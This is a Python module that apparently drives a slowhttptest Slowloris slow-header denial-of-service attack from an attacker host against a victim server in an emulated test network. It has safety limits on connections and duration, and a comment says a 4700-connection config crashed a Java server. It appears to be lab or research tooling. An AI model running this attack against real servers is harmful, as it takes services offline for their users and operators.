#!/usr/bin/env python3

import time

MAX_DURATION = 300
MAX_CONNECTIONS = 10000  # raised from 500 - calibrated attack config uses c=4700
MIN_HEADER_INTERVAL = 1
MAX_HEADER_INTERVAL = 30
MAX_SOURCES = 1
CONNECTION_RATE = 100  # -r: connections opened per second (gradual ramp-up,
                        # matches the manual threshold testing methodology
                        # that confirmed Java's crash point -- NOT tied to -c)

def validate_scenario(scenario):
    if scenario.get("duration", 0) > MAX_DURATION:
        raise ValueError(f"[!] Safety Error: Duration {scenario['duration']}s exceeds MAX_DURATION ({MAX_DURATION}s)")

    if scenario.get("num_connections", 0) > MAX_CONNECTIONS:
        raise ValueError(f"[!] Safety Error: num_connections {scenario['num_connections']} exceeds MAX_CONNECTIONS ({MAX_CONNECTIONS})")

    if scenario.get("num_connections", 0) <= 0:
        raise ValueError("[!] Safety Error: num_connections must be > 0")

    header_interval = scenario.get("header_interval", 0)
    if header_interval < MIN_HEADER_INTERVAL or header_interval > MAX_HEADER_INTERVAL:
        raise ValueError(
            f"[!] Safety Error: header_interval {header_interval}s outside "
            f"allowed range [{MIN_HEADER_INTERVAL}, {MAX_HEADER_INTERVAL}]"
        )

    print("[*] Scenario passed safety limits verification.")

def start_slowhttptest_attack(attacker_host, victim_ip, target_port, scenario, log_prefix="/tmp/slowhttptest_attack"):
    validate_scenario(scenario)

    num_connections = scenario.get("num_connections", 150)
    header_interval = scenario.get("header_interval", 10)
    duration = scenario.get("duration", MAX_DURATION)
    rate = scenario.get("rate", CONNECTION_RATE)
    target_url = f"http://{victim_ip}:{target_port}/"

    print(f"[*] Starting slowhttptest (slow headers / Slowloris mode) -> Target: {target_url}, "
          f"Connections: {num_connections}, Rate: {rate}/s, Header interval: {header_interval}s, Duration: {duration}s")

    attacker_host.cmd(
        f'slowhttptest -H -u {target_url} -c {num_connections} -i {header_interval} '
        f'-l {duration} -r {rate} -g -o {log_prefix} '
        f'> {log_prefix}.log 2>&1 &'
    )
    time.sleep(1)
    pid = attacker_host.cmd("pgrep -o -f 'slowhttptest'").strip().split('\n')[0]

    if not pid:
        raise RuntimeError("[!] Failed to start slowhttptest (no PID found)")

    print(f"[*] slowhttptest running with PID {pid}")
    return pid

def stop_slowhttptest_attack(attacker_host, pid):
    if pid:
        attacker_host.cmd(f'kill {pid} 2>/dev/null')
        time.sleep(0.5)
        attacker_host.cmd("pkill -9 -f 'slowhttptest' 2>/dev/null")
        print(f"[*] slowhttptest (PID {pid}) stopped.")
